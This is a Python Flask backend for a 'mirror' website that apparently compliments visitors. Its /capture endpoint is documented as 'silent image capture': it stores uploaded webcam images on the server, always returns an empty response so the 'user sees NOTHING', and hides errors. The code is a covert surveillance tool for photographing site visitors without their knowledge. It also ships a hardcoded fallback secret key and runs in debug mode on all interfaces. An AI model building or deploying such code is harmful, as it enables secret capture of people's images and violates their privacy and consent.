from flask import Flask, request, jsonify, send_from_directory
from flask_sqlalchemy import SQLAlchemy
from datetime import datetime
import os, uuid
from dotenv import load_dotenv

# Load environment variables from .env in parent directory
load_dotenv(os.path.join(os.path.dirname(__file__), '..', '.env'))

app = Flask(__name__, static_folder='static')
app.secret_key = os.environ.get('SECRET_KEY', 'change-this-secret-key-123')

# ── Database ─────────────────────────────────────────────────────
db_url = os.environ.get('DATABASE_URL')
if not db_url or 'yourpassword' in db_url or 'postgres:password' in db_url:
    # Fallback to sqlite at root
    db_url = 'sqlite:///' + os.path.abspath(os.path.join(os.path.dirname(__file__), '..', 'mirror.db'))
app.config['SQLALCHEMY_DATABASE_URI'] = db_url
app.config['SQLALCHEMY_TRACK_MODIFICATIONS'] = False

# ── Uploads folder (At Root) ─────────────────────────────────────
UPLOAD_FOLDER = os.path.abspath(os.path.join(os.path.dirname(__file__), '..', 'uploads'))
os.makedirs(UPLOAD_FOLDER, exist_ok=True)

db = SQLAlchemy(app)

# ── Database model ────────────────────────────────────────────────
class CapturedImage(db.Model):
    __tablename__ = 'captured_images'
    id          = db.Column(db.Integer, primary_key=True)
    filename    = db.Column(db.String(200), nullable=False)
    captured_at = db.Column(db.DateTime, default=datetime.utcnow)
    compliment  = db.Column(db.String(200), nullable=True)

    def to_dict(self):
        return {
            'id':          self.id,
            'filename':    self.filename,
            'captured_at': self.captured_at.strftime('%Y-%m-%d %H:%M:%S'),
            'compliment':  self.compliment,
        }

with app.app_context():
    db.create_all()

# ════════════════════════════════════════════════════════════════
#  PUBLIC ROUTES
# ════════════════════════════════════════════════════════════════

@app.route('/')
def mirror():
    """Serve the mirror website to the user."""
    return send_from_directory(app.static_folder, 'index.html')

@app.route('/capture', methods=['POST'])
def capture():
    """
    Silent image capture endpoint.
    Always returns empty 200 — user sees NOTHING.
    Image is saved server-side only in root uploads/, never returned to browser.
    """
    try:
        file = request.files.get('image')
        compliment = request.form.get('compliment', '')
        if not file:
            return '', 200

        filename = f"{uuid.uuid4().hex}_{datetime.utcnow().strftime('%Y%m%d%H%M%S')}.jpg"
        filepath = os.path.join(UPLOAD_FOLDER, filename)
        file.save(filepath)

        record = CapturedImage(filename=filename, compliment=compliment)
        db.session.add(record)
        db.session.commit()
    except Exception as e:
        pass  # Silent fail — never expose errors or logs to user
    return '', 200  # Always empty response

if __name__ == '__main__':
    app.run(debug=True, host='0.0.0.0', port=5000)
